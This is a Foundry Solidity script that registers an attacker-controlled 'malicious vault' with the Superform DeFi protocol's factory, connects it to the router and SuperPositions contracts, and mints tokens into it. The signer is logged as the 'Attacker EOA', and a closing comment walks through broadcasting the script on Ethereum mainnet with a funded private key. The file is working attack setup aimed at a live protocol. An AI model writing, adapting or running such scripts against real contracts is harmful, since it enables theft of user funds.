// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import "forge-std/Script.sol";
import "forge-std/console.sol";

// ===== INTERFACES =====

interface ISuperRegistry {
    function getAddress(bytes32) external view returns (address);
}

interface ISuperformFactory {
    function createSuperform(uint32 formImplementationId_, address vault_) external returns (uint256 superformId_, address superform_);
    function getSuperform(uint256 superformId) external view returns (address, uint32, uint64);
}

interface MaliciousVault {
    function setRouter(address _router, address _superPositions, uint256 _superformId) external;
    function setFactory(address _factory) external;
}

interface MaliciousToken {
    function mint(address to, uint256 amount) external;
}

// ===== MAIN SCRIPT CONTRACT =====

contract CreateMaliciousSuperform is Script {
    // MAINNET values should be replaced with actual deployed contract addresses!
    address constant SUPER_REGISTRY = 0x17A332dC7B40aE701485023b219E9D6f493a2514;
    address constant MALICIOUS_VAULT = 0x03470746a2599718fA55aca1bD1D41d161cf4E84;
    address constant MALICIOUS_TOKEN = 0xEdE412ec5A1BCd121b93585dFa8Bd604D5aE0325;

    // === IMPORTANT ===
    // Before running on ETH mainnet, _replace_ the above addresses with the real deployed contract addresses!
    // You must deploy (and fund if needed) the vault and token contracts to expected addresses and confirm their ABI compatibility.

    // Mainnet private key input should be kept secure and _never_ in source.
    function run() external {
        // SECURITY: Read mainnet private key from environment variable, never hardcode it!
        uint256 privateKey = vm.envUint("MAINNET_PK");
        require(privateKey != 0, "Set MAINNET_PK in your .env file");
        address sender = vm.addr(privateKey);

        // Confirm sender address has sufficient ETH for gas
        console.log("Attacker EOA (msg.sender):", sender);

        // Lookup factory
        address factory = ISuperRegistry(SUPER_REGISTRY).getAddress(keccak256("SUPERFORM_FACTORY"));
        require(factory != address(0), "SUPERFORM_FACTORY not set in registry");

        // Lookup router and superPositions from registry
        address router = ISuperRegistry(SUPER_REGISTRY).getAddress(keccak256("SUPERFORM_ROUTER"));
        address superPositions = ISuperRegistry(SUPER_REGISTRY).getAddress(keccak256("SUPER_POSITIONS"));
        require(router != address(0), "SUPERFORM_ROUTER not set in registry");
        require(superPositions != address(0), "SUPER_POSITIONS not set in registry");

        // Print info
        console.log("Super Registry:", SUPER_REGISTRY);
        console.log("Factory:", factory);
        console.log("Vault:", MALICIOUS_VAULT);
        console.log("SuperPositions:", superPositions);
        console.log("Router:", router);

        vm.startBroadcast(privateKey);

        // Create a new Superform for our malicious vault (FormImplId=1 is common, confirm on mainnet registry if needed)
        (uint256 superformId, address superform) = ISuperformFactory(factory).createSuperform(1, MALICIOUS_VAULT);

        console.log("Created superformId:", superformId);
        console.log("Superform address:", superform);

        // Configure the vault so the Superform can interact through router and superPositions
        MaliciousVault vault = MaliciousVault(MALICIOUS_VAULT);
        vault.setRouter(router, superPositions, superformId);
        vault.setFactory(factory);

        // Mint tokens to vault if the token supports it (on mainnet, only if contract allows EOA mint)
        // Remove/comment this out if token contract disables public mint on mainnet
        try MaliciousToken(MALICIOUS_TOKEN).mint(address(vault), 1_000_000 ether) {
            console.log("Minted tokens to vault");
        } catch {
            console.log("Minting failed/disabled on mainnet; skipping.");
        }

        console.log("Vault configured and (possibly) funded!");

        vm.stopBroadcast();

        // Confirm registry entry for the new superform
        (address vaultAddr, uint32 formImplId, uint64 chainId) = ISuperformFactory(factory).getSuperform(superformId);
        console.log("Verification - Vault address:", vaultAddr);
        console.log("Verification - Form impl ID:", formImplId);
        console.log("Verification - Chain ID:", chainId);
    }
}

/*
======================
ETHEREUM MAINNET GUIDANCE
======================

- Review ALL contract addresses. These must point to real, deployed mainnet contracts with the exact expected ABIs.
- DO NOT use well-known anvil/test keys for mainnet. Always use a secure, secret, funded EOA with the private key provided via environment variable (as above).
- This script requires that the deployer EOA has mainnet ETH to pay gas.
- If MALICIOUS_TOKEN does not allow public mint, comment/remove the mint call.
- If registry entries are missing/wrong, retrieve the correct addresses on mainnet from the registry owner/project.
- FormImplId may differ for mainnet installations—use the correct implementation id for your vault type.
- This script structure (with input .env for key, address lookups, and checks) is mainnet compatible if all requirements are met.

Usage:
  1. Deploy required contracts; obtain addresses for registry, vault, and token on mainnet.
  2. Set your funded mainnet deploy key as MAINNET_PK in your .env file.
  3. (Optional) Update mint logic depending on your token permissions.
  4. Run with forge: forge script script/CreateMaliciousSuperform.s.sol --fork-url $MAINNET_RPC_URL --broadcast --verify

======================
*/